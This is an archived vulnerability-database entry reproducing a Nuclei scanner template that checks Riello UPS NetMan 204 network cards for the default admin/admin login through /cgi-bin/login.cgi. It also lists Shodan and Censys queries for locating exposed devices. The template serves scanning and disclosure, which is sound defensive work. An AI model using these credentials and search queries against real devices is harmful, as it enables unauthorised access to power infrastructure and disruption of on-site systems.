---
title: 'netman-default-login: Riello UPS NetMan 204 Network Card - Default Login'
cve: ''
severity: 高危
type: ''
vendor: riello-ups
product: Riello UPS NetMan 204 Network Card
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/riello/netman-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ntMIwvemnVP_w31fSnsPnDtILq48n8MftNAwcq63UBBIheQiYMKryzqc34h3qrSzMvOvzR5_pl3qQS6AZDD9i3RKXMEicwUmin3wyhGrFuVt9V8T8qyF
references:
- https://www.riello-ups.com/uploads/file/325/1325/0MNACCSA4ENQC__MAN_ACC_NETMAN_204_QST_EN_.pdf
- https://www.riello-ups.com/uploads/file/301/1301/0MNACCSA4ENUB__MAN_ACC_NETMAN_204_EN_.pdf
- https://www.riello-ups.com/uploads/file/768/2768/0MNACCSA4ENUL__MAN_ACC_NETMAN_204_EN_.pdf
- https://s4e.io/tools/riello-ups-netman-204-network-card-default-login-scanner
- https://www.nsse.co.uk/assets/pdf/NETMAN-204-Quick-Start-Guide.pdf
- https://www.exploit-db.com/exploits/41208
- https://www.riello-ups.de/fileadmin/redaktion/PDF-Produktblaetter-Zubehoer/Riello-UPS_Netman_204_Plus.pdf
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/riello/netman-default-login.yaml
- https://cdn.autosolar.es/pdf/Riello-Netman-204-manual.pdf
- https://www.manualslib.com/manual/1449286/Riello-Ups-Netman204.html?page=2
---

# netman-default-login: Riello UPS NetMan 204 Network Card - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ntMIwvemnVP_w31fSnsPnDtILq48n8MftNAwcq63UBBIheQiYMKryzqc34h3qrSzMvOvzR5_pl3qQS6AZDD9i3RKXMEicwUmin3wyhGrFuVt9V8T8qyF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Riello UPS NetMan 204 Network Card
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default logins on Riello UPS NetMan 204 is used. Attacker can access to UPS and attacker can manipulate the UPS settings to disrupt the onsite systems.

## PoC

```yaml
id: netman-default-login

info:
  name: Riello UPS NetMan 204 Network Card - Default Login
  author: mabdullah22
  severity: high
  description: |
    Default logins on Riello UPS NetMan 204 is used. Attacker can access to UPS and attacker can manipulate the UPS settings to disrupt the onsite systems.
  reference:
    - https://www.riello-ups.com/
  classification:
    cpe: cpe:2.3:o:riello-ups:netman_204_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: "true"
    max-request: 1
    vendor: riello-ups
    product: netman_204_firmware
    shodan-query: title:"Netman"
    censys-query: services.http.response.body:"Netman204"
  tags: default-login,netman,vuln

http:
  - raw:
      - |
        GET /cgi-bin/login.cgi?username={{username}}&password={{password}} HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"response": "ok",'
          - '"message": "Welcome."'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cc8e480293dafb7e253da4c30c50764956c03dc639ee14f9c20ebf75b1d647d402204e396cbe3ece7973e872464eb290730622606b6e0a74b7c2c37853fdebb6a9ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netman-default-login-riello-ups-netman-204-network-card-default-login.yaml`](../../pocs/2025/2025_netman-default-login-riello-ups-netman-204-network-card-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/riello/netman-default-login.yaml
- https://www.riello-ups.com/uploads/file/325/1325/0MNACCSA4ENQC__MAN_ACC_NETMAN_204_QST_EN_.pdf
- https://www.riello-ups.com/uploads/file/301/1301/0MNACCSA4ENUB__MAN_ACC_NETMAN_204_EN_.pdf
- https://www.riello-ups.com/uploads/file/768/2768/0MNACCSA4ENUL__MAN_ACC_NETMAN_204_EN_.pdf
- https://s4e.io/tools/riello-ups-netman-204-network-card-default-login-scanner
- https://www.nsse.co.uk/assets/pdf/NETMAN-204-Quick-Start-Guide.pdf
- https://www.exploit-db.com/exploits/41208
- https://www.riello-ups.de/fileadmin/redaktion/PDF-Produktblaetter-Zubehoer/Riello-UPS_Netman_204_Plus.pdf
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/riello/netman-default-login.yaml
- https://cdn.autosolar.es/pdf/Riello-Netman-204-manual.pdf
- https://www.manualslib.com/manual/1449286/Riello-Ups-Netman204.html?page=2
